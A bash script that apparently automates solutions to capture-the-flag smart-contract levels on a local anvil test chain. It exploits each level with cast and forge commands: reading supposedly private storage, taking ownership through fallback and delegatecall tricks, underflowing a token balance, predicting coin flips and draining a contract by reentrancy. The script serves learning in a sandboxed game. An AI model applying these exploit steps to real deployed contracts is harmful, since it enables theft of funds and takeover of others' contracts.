# Runs inside the container. Every line that starts with $ is the command that runs right after it.
set -euo pipefail
# Three of the test accounts every local chain has. The first one plays the game's part.
game=0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 me=0x70997970C51812dc3A010C7d01b50e0d17dc79C8 someone=0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC
export ETH_FROM=$me ETH_RPC_URL=http://127.0.0.1:8545
anvil --silent & trap "kill $!" EXIT
until cast block-number >/dev/null 2>&1; do sleep 0.1; done

run() { printf '$ %s\n' "$1"; eval "$1"; }
short() { sed -E '/^$/d; s/(0x[0-9a-fA-F]{6})[0-9a-fA-F]{34}/\1…/g'; } # shorter addresses, so a line fits on the screen
deploy() { forge create --unlocked --broadcast "$1" "${@:2}" | awk '/Deployed to/ { print $3 }'; }
start() { # the game's factory makes a new level for me
  printf '\n%s\n' "== $1"
  factory=$(ETH_FROM=$game deploy "$1Factory")
  level=$(cast call --from $game "$factory" 'createInstance(address)(address)' $me --value "${2:-0}")
  cast send --unlocked --from $game "$factory" 'createInstance(address)' $me --value "${2:-0}" >/dev/null
}
finish() { echo "The game says solved: $(cast call --from $game "$factory" 'validateInstance(address,address)(bool)' "$level" $me)"; }

hello() {
  start Instance
  run 'cast call $level "info()(string)"'
  run 'cast call $level "info1()(string)"'
  run 'cast call $level "info2(string)(string)" hello'
  run 'cast call $level "infoNum()(uint8)"'
  run 'cast call $level "info42()(string)"'
  run 'cast call $level "theMethodName()(string)"'
  run 'cast call $level "method7123949()(string)"'
  run 'password=$(cast call $level "password()(string)" | tr -d \"); echo "${password:0:3}…"'
  run 'cast send --unlocked $level "authenticate(string)" "$password" | grep status'
  finish
}
fallback() {
  start Fallback
  run 'cast call $level "owner()(address)"'
  run 'cast send --unlocked $level "contribute()" --value 1 | grep status'
  run 'cast send --unlocked $level --value 1 | grep status'
  run 'cast call $level "owner()(address)"'
  run 'cast send --unlocked $level "withdraw()" | grep status'
  run 'cast balance $level'
  finish
}
fallout() {
  start Fallout
  run 'cast send --unlocked $level "Fal1out()" | grep status'
  run 'cast call $level "owner()(address)"'
  finish
}
telephone() {
  start Telephone
  run 'cast send --unlocked $level "changeOwner(address)" $me | grep status'
  run 'cast call $level "owner()(address)"'
  run 'deploy Middleman --constructor-args $level'
  run 'cast call $level "owner()(address)"'
  finish
}
delegation() {
  start Delegation
  run 'tx=$(cast send --async --unlocked $level "pwn()"); cast receipt $tx status'
  run 'cast call $level "owner()(address)"'
  run 'cast run --quick --label $level:Delegation $tx | short'
  run 'cast send --unlocked $level "pwn()" --gas-limit 100000 | grep status'
  run 'cast call $level "owner()(address)"'
  finish
}
coinflip() {
  start CoinFlip
  run 'guesser=$(deploy Guesser)'
  run 'for i in {1..10}; do cast send --unlocked $guesser "guess(address)" $level >/dev/null; done'
  run 'cast call $level "consecutiveWins()(uint256)"'
  finish
}
vault() {
  start Vault
  run 'password=$(cast storage $level 1); echo "${password:0:8}…"'
  run 'cast send --unlocked $level "unlock(bytes32)" $password | grep status'
  finish
}
privacy() {
  start Privacy
  run 'forge inspect Privacy storage-layout | grep "| " | cut -d"|" -f2-6'
  run 'cast storage $level 2'
  run 'data=$(cast storage $level 5); echo "${data:0:10}…"'
  run 'cast send --unlocked $level "unlock(bytes16)" ${data:0:34} | grep status'
  finish
}
token() {
  start Token
  run 'cast call $level "balanceOf(address)(uint256)" $me'
  run 'cast send --unlocked $level "transfer(address,uint256)" $someone 21 | grep status'
  run 'cast call $level "balanceOf(address)(uint256)" $me'
  finish
}
force() {
  start Force
  run 'cast send --unlocked $level --value 1 --gas-limit 100000 | grep status'
  run 'deploy Push --value 1 --constructor-args $level'
  run 'cast balance $level'
  finish
}
king() {
  start King 0.001ether
  run 'cast call $level "prize()(uint256)"'
  run 'deploy Squatter --value 0.001ether --constructor-args $level'
  run 'cast send --unlocked --from $someone $level --value 1ether --gas-limit 100000 | grep status'
  run 'cast call $level "_king()(address)"'
  finish
}
reentrance() {
  start Reentrance 0.001ether
  run 'thief=$(deploy Thief)'
  run 'tx=$(cast send --async --unlocked $thief "rob(address)" $level --value 0.0005ether)'
  run 'cast run --quick --label $level:Level --label $thief:Thief --label $me:Me $tx | short'
  run 'cast balance $level'
  run 'cast call $level "balanceOf(address)(uint256)" $thief'
  finish
}
newcompiler() { # an experiment that isn't in the game: the same level, built with Solidity 0.8
  printf '\n%s\n' '== Reentrance, built with Solidity 0.8'
  level=$(deploy ReentranceNew) thief=$(deploy Thief)
  run 'cast send --unlocked $level --value 0.001ether | grep status'
  run 'tx=$(cast send --async --unlocked $thief "rob(address)" $level --value 0.0005ether --gas-limit 500000)'
  run 'cast run --quick --label $level:Level --label $thief:Thief --label $me:Me $tx | short'
  run 'cast balance $level'
}

[ $# -gt 0 ] || set -- hello fallback fallout telephone delegation coinflip vault privacy token force king reentrance newcompiler
for name; do "$name"; done
